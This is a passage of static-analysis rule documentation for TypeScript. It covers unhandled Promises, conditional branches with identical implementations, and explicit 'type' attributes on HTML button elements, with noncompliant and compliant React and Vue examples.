  subscribers.map(subscriber => subscriber.notify()); // Noncompliant: an array of unhandled Promises
}
```

**Compliant solution**

```
async function notifyAll(subscribers) {
  await Promise.all(subscribers.map(subscriber => subscriber.notify()));
}
```

**Noncompliant code example**

```
function onClick() {
  trackEvent('button_clicked'); // Noncompliant: the Promise is left unhandled and is not marked as intentionally ignored
}
```

**Compliant solution**

```
function onClick() {
  // The analytics call is not expected to fail in a way that matters here.
  void trackEvent('button_clicked');
}
```

### Rule typescript:S3923

**All branches in a conditional structure should not have exactly the same implementation**

#### Why it matters

Having all branches of a `switch` or `if` chain with the same implementation indicates a problem.

In the following code:

```
if (b == 0) {  // Noncompliant
  doOneMoreThing();
}
else {
  doOneMoreThing();
}

let a = (b == 0) ? getValue() : getValue();   // Noncompliant

switch (i) {  // Noncompliant
  case 1:
    doSomething();
    break;
  case 2:
    doSomething();
    break;
  case 3:
    doSomething();
    break;
  default:
    doSomething();
}
```

Either there is a copy-paste error that needs fixing or an unnecessary `switch` or `if` chain that should be removed.

**Exceptions**

This rule does not apply to `if` chains without `else`, nor to `switch` without a `default` clause.

```
if(b == 0) {    //no issue, this could have been done on purpose to make the code more readable
  doSomething();
} else if(b == 1) {
  doSomething();
}
```

### Rule typescript:S9011

**"\<button>" elements should have a valid "type" attribute, explicitly set when associated with a "\<form>"**

#### Why it matters

A `<button>` element without an explicit `type` attribute defaults to `type="submit"` per the HTML Living
Standard. When such a button is inside a `<form>`, clicking it can submit the form, even if that was not the developer’s intent. This
is especially error-prone for buttons meant to trigger something other than submission, such as clearing a field or closing a dialog: without an
explicit `type`, they can unexpectedly submit the enclosing form, potentially triggering an unwanted request or navigation.

A `<button>` can also be associated with a `<form>` it is not nested in, by referencing the form’s
`id` through a `form` attribute; such a button is just as likely to trigger an unintended submission.

The HTML specification defines three valid type values for buttons: `submit`, `reset`, and `button`. A
`<button>` with an invalid `type` value, e.g. `type="action"`, is always flagged, regardless of whether the
button is inside a `<form>`: the value is not a mistake that only matters in some contexts, and if the button is ever moved into a
`<form>` or reused there, it silently falls back to the same unintended `submit` behavior described above.

Setting an explicit `type` on buttons inside a `<form>` or associated with one through a `form` attribute,
and always using a valid value, removes this ambiguity and makes each button’s purpose explicit regardless of the browser rendering it.

This rule does not raise an issue for a missing `type` only when the `<button>` is neither inside a
`<form>` nor associated with one through a `form` attribute, since there is then no submission to trigger. In React:

```
function Toolbar() {
  return <button>Menu</button>; // Compliant: not inside a <form> and has no "form" attribute
}
```

In a Vue template:

```
<template>
  <button>Menu</button> <!-- Compliant: not inside a <form> and has no "form" attribute -->
</template>
```

**Noncompliant code example**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button>Search</button> // Noncompliant: defaults to type="submit"
      <button onClick={handleClear}>Clear</button> // Noncompliant: defaults to type="submit"
    </form>
  );
}
```

**Compliant solution**

```
function SearchForm() {
  return (
    <form action="/search">
      <input type="text" name="q" />
      <button type="submit">Search</button>
      <button type="button" onClick={handleClear}>Clear</button>
    </form>
  );
}
```

**Noncompliant code example**

```
<template>
  <button type="action">Save</button> <!-- Noncompliant: "action" is not a valid type -->
</template>
```

**Compliant solution**

```
<template>
  <button type="submit">Save</button>
</template>
```

**Noncompliant code example**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search">Clear</button> <!-- Noncompliant: defaults to type="submit" and submits the "search" form -->
</template>
```

**Compliant solution**

```
<template>
  <form id="search" action="/search"></form>
  <button form="search" type="button">Clear</button>
</template>
```
